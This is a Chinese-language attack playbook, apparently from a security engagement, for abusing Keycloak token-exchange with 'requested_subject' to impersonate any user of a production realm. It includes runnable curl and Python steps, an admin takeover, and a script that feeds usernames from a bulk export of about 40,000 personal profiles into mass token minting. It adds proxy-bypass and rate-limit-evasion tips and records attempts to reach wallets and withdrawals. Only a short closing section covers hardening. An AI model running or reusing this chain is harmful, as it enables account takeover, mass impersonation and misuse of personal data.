# Keycloak token-exchange requested_subject 未授权用户模拟

## 一句话
持有 realm 内**任意**有效 access_token 的人，可调 token-exchange 并带 `requested_subject=<任意用户名>`，
为 **任意其他用户**签发 access_token / id_token（实测 30 天有效），且 userinfo 端点认可该令牌 ⇒ 身份层账号接管。

## 前置条件
1. 目标 Keycloak realm 已开启 token-exchange（`--features=token-exchange` / 老版默认带 legacy exchange），且存在**公开客户端**（无 client_secret，前端 OIDC 客户端通常如此）。
2. 该客户端被 realm 的 exchange 策略允许作为请求方（实测成立时无需任何额外角色）。
3. 自己手里有 **realm 内任意一个可登录账号**。两条路：
   - 自助注册（PAM `/identity-management/v1/register` 等匿名注册口）；
   - 或任何**已登记的测试玩家账号**（本项目即有，用户名/口令以 <REDACTED> 占位，勿写原文入库）。
   账号不需要任何特权。
4. 公开客户端需同时开启 **Direct Access Grant**（ROPC，`grant_type=password`），否则第 1 步取不到 subject_token。

## 复现步骤

### 0. 定位端点与 client_id
```
https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/token
https://<HOST>/keycloak/realms/<REALM>/.well-known/openid-configuration   # 确认 token_endpoint / grant_types_supported 含 token-exchange
```
client_id 从前端 SPA 的 JS（keycloak-js 初始化参数 `clientId`）或登录页表单里取，通常是 `web-<product>` 之类的公开客户端。
注意区分环境：同一品牌可能有 central / prod 两套 Keycloak，**client_id 与能力并不通用**（见「常见失败原因」）。

### 1. 用自有账号换 subject_token（password grant / ROPC）
```
curl -sk --noproxy '*' -X POST \
  'https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode 'client_id=web-<product>' \
  --data-urlencode 'username=<自有账号>' \
  --data-urlencode 'password=<口令>' \
  --data-urlencode 'scope=openid'
```
返回 `{"access_token":"eyJ...","expires_in":2592000,...}`；解 JWT 确认 `preferred_username` 是自有账号。
（本环境实测 200 + `token_type=Bearer`，说明公开 client 的 Direct Access Grant 是开着的。）

### 2. 关键一发：requested_subject 换成受害者用户名
```
TOK=<第1步 access_token>
curl -sk --noproxy '*' -X POST \
  'https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=urn:ietf:params:oauth:grant-type:token-exchange' \
  --data-urlencode 'client_id=web-<product>' \
  --data-urlencode "subject_token=$TOK" \
  --data-urlencode 'subject_token_type=urn:ietf:params:oauth:token-type:access_token' \
  --data-urlencode 'requested_token_type=urn:ietf:params:oauth:token-type:access_token' \
  --data-urlencode 'requested_subject=<受害者用户名>'
```
判据：**HTTP 200**，响应含新的 `access_token` 与 `id_token`，`expires_in` = realm 的 access token lifespan（实测 2592000 = 30 天）。
把返回的 access_token 的第二段 base64url 解码，`sub` / `preferred_username` / `email` 全部变成受害者：

```python
import base64, json, sys
p = sys.argv[1].split('.')[1]
print(json.loads(base64.urlsafe_b64decode(p + '=' * (-len(p) % 4))))
```
实测 admin 令牌 claim：`preferred_username=admin`、`sub=82b92317-88a3-4dc6-a19d-23eb927169a6`、`email=admin@<target-domain>`、`max_access=owner`、`aud=account`、`exp=+30天`。
另有 `sid`（会话 ID）随签发变化，可用于判断是否为新建会话。

### 3. 证明令牌在服务端真实生效
```
curl -sk --noproxy '*' \
  -H 'Authorization: Bearer <第2步 access_token>' \
  'https://<HOST>/keycloak/realms/<REALM>/protocol/openid-connect/userinfo'
```
期望 200 且返回受害者 `sub` / `preferred_username` / `email` / realm 自定义 claim（如 `max_access`、`tenant`）。
若 userinfo 返回身份后仍要评估下游：把同一令牌带到业务网关，看它是否只做 JWT 签名/iss 校验（能过）还是另有 `x-allowed-authn`、角色、设备绑定等二次校验（过不去）。

### 4. 用 account REST 证明「真实在用账号」并读其账户面数据
```
curl -sk --noproxy '*' \
  -H 'Authorization: Bearer <admin 令牌>' \
  -H 'Accept: application/json' \
  'https://<HOST>/realms/<REALM>/account/sessions'
```
实测 200（4189B），返回该用户名下多条会话，其中含**其它公网 IP** 的登录记录、`client=web-<product>`。
这一步的价值：① 证明被模拟的不是空壳账号；② 给出该管理员的真实使用 IP/客户端，可评估共享账号与持续接管；③ 说明 account REST 是令牌可用的下游面。

### 5. 必做阴性对照（区分"真越权"与"端点通用放行"）
```
--data-urlencode 'requested_subject=zzz-nonexistent-abc123'
--data-urlencode 'requested_subject=00000000-0000-0000-0000-000000000000'
```
期望 **HTTP 403** `{"error":"access_denied","error_description":"Client not allowed to exchange"}`。
拿到 200 才是真越权；如果对照也 200，说明签发的只是个空壳/自签语义，不能算接管。
另需换实例对照：central 实例同法返回 **400 "not supported for standard token exchange"**，即该实例的 exchange 实现/策略不同，不能把一处成立套到另一处。

## 链式放大：把 PII 全量导出当作 requested_subject 名册（2026-11-08 实测）

单靠 token-exchange 只能冒充"已知用户名"的人。把它与 PAM `/profiles/v1/profiles` 整库导出（kb 1067）串起来，就**不需要猜用户名**：

导出 JSON 里每条档案同时有 `id`（PAM 玩家 UUID）和 `username`（即 Keycloak `preferred_username`）。
把 username 列成字典直接灌进 `requested_subject`，即可批量铸造任意真实玩家 / 内部员工的身份令牌。

实测（同 realm、同公开 client）：
1) 导出：`GET https://api.<brand>-pam-prod.<tld>/profiles/v1/profiles`，头 `Authorization: Bearer <bo-admin 服务账号 token>` + `X-Tenant-Id: <tenant>`
   → 200、60,254,844B、JSON 数组 40,000 条；username/email 各 39,999、出生日期 30,480、街道地址 935、税号 19；
   其中 `@<brand>` 企业邮箱 129 个（内部员工）、档案标注 manual-adjustment/credit/debit 的调账账号 3 个。
2) 名册批处理（限速 1-2 req/s，记录每个 200，别把 403/400 当成功）：
```python
import json, requests
S = requests.Session(); S.trust_env = False          # 绕过系统代理
rows = json.load(open("profiles.json"))
names = [r.get("username") for r in rows if r.get("username")]
for u in names:
    r = S.post(f"{KC}/realms/{REALM}/protocol/openid-connect/token", data={
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "client_id": "web-<product>",
        "subject_token": SUBJECT_TOKEN,
        "subject_token_type": "urn:ietf:params:oauth:token-type:access_token",
        "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
        "requested_subject": u,
    })
    if r.status_code == 200:
        at = r.json().get("access_token")
        save(u, at)            # 立刻落盘，别堆内存
```
3) 判据：`200` + JWT 的 `sub` **等于导出档案的 `id`**，`preferred_username`/`email` 与档案一致。
   这样一次批跑就顺带建出「用户名 ↔ 玩家 UUID」映射表，后续打 PAM `/wallets/v1/user/<uuid>/...` 等按 UUID 的业务读面不用再枚举。
4) 实测两例（已脱敏）：真实玩家 → 200 2523B，sub 与档案 id 一致；内部员工（`@<brand>` 邮箱）→ 200 2524B。
   注意：铸出的**玩家**令牌 `roles` 只有 `account: manage-account / manage-account-links / view-profile`，
   并没有业务后台角色；能不能进后台要看该用户本身在 realm 里的角色，别把"能冒充玩家"当成"拿到后台"。

## 影响边界（实测记录，打资金面时必读）
- 成功面：OIDC 客户端、Keycloak 自身会话（`/account/sessions` 可读）、任何"只信 realm JWT + 用户名"的下游。
- 失败面：① 业务网关仍有自己的授权层（实测 PAM `/wallets/v1/user/<sub>/wallets` 返回 401 `x-allowed-authn:false`，即该网关不看 Keycloak 身份）；
  ② 玩家端 `app.<brand>.<tld>/api/v1/cashier/*` 带玩家身份令牌 → 401 `Invalid or expired token`（另有签名/会话体系）；
  ③ Keycloak admin REST 需要目标用户在 realm-management 里有 admin 角色，普通用户/`max_access=owner` 的业务 claim 不等于 Keycloak admin，返回 403。
- 结论口径：这是**身份层接管**，不要写成"拿到后台/资金权限"，除非另有下游证据。本次据此未打通出款链路。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 403 `Client not allowed to exchange` | 该 client 未被 realm 的 exchange 策略允许（换前端其它 public client 再试），或 `requested_subject` 用户不存在 / 不在允许的 audience 内 |
| 400 `Invalid token` | subject_token 过期/被其他 client 签发；用同 realm 同一 client 现取 |
| 400 `requested_subject not found` | 传的是 UUID 而策略按 username 解析，或反之；两种都试 |
| 400 `not supported for standard token exchange` | 该实例不支持 legacy `requested_subject`（新版标准 exchange 语义不同）；换实例或改走 `audience`+角色授权 |
| 400 `invalid_grant`（password grant 阶段） | 账号口令错 / 该 client 未开 Direct Access Grant / realm 要求 MFA；换已登记测试玩家或先自助注册 |
| `client_id` 在该实例 `NOTFOUND` | central 与 prod 的 client 清单不同；client_id 只在其所属实例有效 |
| 200 但 JWT 里用户名没变 | 服务端忽略了 requested_subject（该参数被过滤），换 `requested_issuer`/`audience` 组合，或视为不支持 |
| token-exchange grant 未列在 well-known 的 grant_types_supported | realm 未开 feature，路线证否 |
| 批量跑时大量 429 / 连接重置 | 有边缘限速；降到 1-2 req/s，直连真 IP（`--noproxy '*'`），别共用代理出口 |

## 负面对照（本环境实测，避免重复试错）
- central 实例用同一手法 → 400 `not supported for standard token exchange`；该实例上 `web-<product>` 客户端 **NOTFOUND**。
- `admin/admin123` 在两个实例的 password grant 均 `invalid_grant`（弱口令路线证否）。
- 拿到 admin 身份令牌后：Keycloak admin REST 403、PAM 网关 401 `x-allowed-authn:false` ⇒ 直改余额/提现不可行。
- 用 PII 导出的 username 批量换出的**玩家**令牌同样过不了 PAM `/wallets/*`（401）与玩家端 cashier（401）。

## 加固视角（写报告用）
- realm 的 token-exchange 策略必须加"请求方 client 只能为自身或明确白名单的 audience 换 token"，并禁用 `requested_subject` 自由指定。
- 公开客户端不应被授予 impersonation/exchange 权限，也不应开 Direct Access Grant（改用 authorization code + PKCE）。
- 缩短 access token lifespan（30 天为严重配置错误）。
- 管理员账号与业务玩家账号分离 realm/client，避免业务 claim（如 `max_access=owner`）被误当作管理权限。
- 档案导出口（如 `/profiles/v1/profiles`）必须分页 + 按调用者范围过滤 + 导出审计，否则它就是现成的 impersonation 名册。
